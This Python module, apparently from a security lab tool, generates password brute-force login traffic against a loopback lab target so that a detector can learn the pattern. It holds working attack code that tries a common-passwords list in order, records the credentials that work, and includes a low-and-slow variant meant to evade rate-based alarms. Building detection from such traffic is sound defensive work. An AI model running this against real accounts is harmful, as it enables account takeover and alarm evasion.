"""Password brute force - OWASP A07, CWE-307, MITRE T1110.001.

Brute force tries many passwords against a *single* account until one works.
Here one or two usernames (default ``["admin"]``) are tested against the
public "10k most common passwords" list, **in order** - exactly what an
attacker does, and the reason weak passwords are dangerous. The lab's
``admin`` account uses ``cowboy`` (position 100 of that list), so an un-blocked
run finds it.

What the detector should learn: brute force is invisible in any *single*
request (a normal login), but the *behaviour* over a minute is not - a burst of
failed logins (HTTP 401) against one username from one IP.

Variants: ``fast`` (10-30 req/s), ``slow`` (low-and-slow, 0.2-1 req/s, meant to
stay under rate-based alarms), ``default`` (~5 req/s). ``stop_on_success=True``
stops at the first valid password.
"""
from __future__ import annotations

import asyncio
from typing import Any

from aegis.attacks import payloads as pl
from aegis.attacks.common import (
    DEFAULT_TARGET, AttackConfig, AttackResult, Shot, drive, enc, make_config, new_result,
)
from aegis.core.net import BROWSER_USER_AGENTS

FAMILY = "brute_force"
_DEFAULT_COUNT = 300            # bare call (no duration/count): try 300 passwords

_VARIANTS: dict[str, dict[str, Any]] = {
    "default": {"rate": 5.0, "concurrency": 2, "src_n": 1, "ua": None},
    "fast": {"rate": 20.0, "concurrency": 6, "src_n": 1, "ua": "hydra/9.5"},
    "slow": {"rate": 0.6, "concurrency": 1, "src_n": 1, "ua": BROWSER_USER_AGENTS[1]},
}


async def run(target: str = DEFAULT_TARGET, **kwargs: Any) -> AttackResult:
    """Run a brute-force campaign against ``target`` (loopback only)."""
    variant = kwargs.get("variant") if kwargs.get("variant") in _VARIANTS else "default"
    v = _VARIANTS[variant]
    kwargs["variant"] = variant

    usernames = kwargs.get("usernames")
    if usernames is None:
        single = kwargs.get("username")
        usernames = [single] if single else ["admin"]
    usernames = list(usernames)[:2]
    stop_on_success = bool(kwargs.get("stop_on_success", False))

    if kwargs.get("duration") is None and kwargs.get("count") is None:
        kwargs["count"] = _DEFAULT_COUNT

    cfg = make_config(FAMILY, target, kwargs, variant=variant, rate=v["rate"],
                      concurrency=v["concurrency"], src_n=v["src_n"], user_agent=v["ua"])
    result = new_result(cfg, "bruteforce")
    result.details["usernames"] = usernames

    stop = cfg.stop_event or asyncio.Event()
    cfg.stop_event = stop

    passwords = pl.get_pool("passwords")
    if cfg.n_shards > 1:
        passwords = pl.shard(passwords, cfg.payload_shard or 0, cfg.n_shards) or passwords

    def _classify(res: AttackResult, shot: Shot, status: int, headers: Any, text: str, elapsed: float) -> None:
        if status == 200:
            res.successes += 1
            cred = f"{shot.meta['username']}:{shot.meta['password']}"
            found = res.details.setdefault("found", [])
            if cred not in found:
                found.append(cred)
            if stop_on_success:
                stop.set()

    def plan_factory(_cfg: AttackConfig) -> Any:
        async def gen():
            while True:
                for user in usernames:
                    for pw in passwords:
                        yield Shot("POST", "/login",
                                   body=f"username={enc(user)}&password={enc(pw)}",
                                   content_type="application/x-www-form-urlencoded",
                                   read_body=False, meta={"username": user, "password": pw})
                if _cfg.duration is None:     # finite: one sweep of the password list
                    break
        return gen()

    await drive(cfg, result, plan_factory(cfg), _classify)
    return result
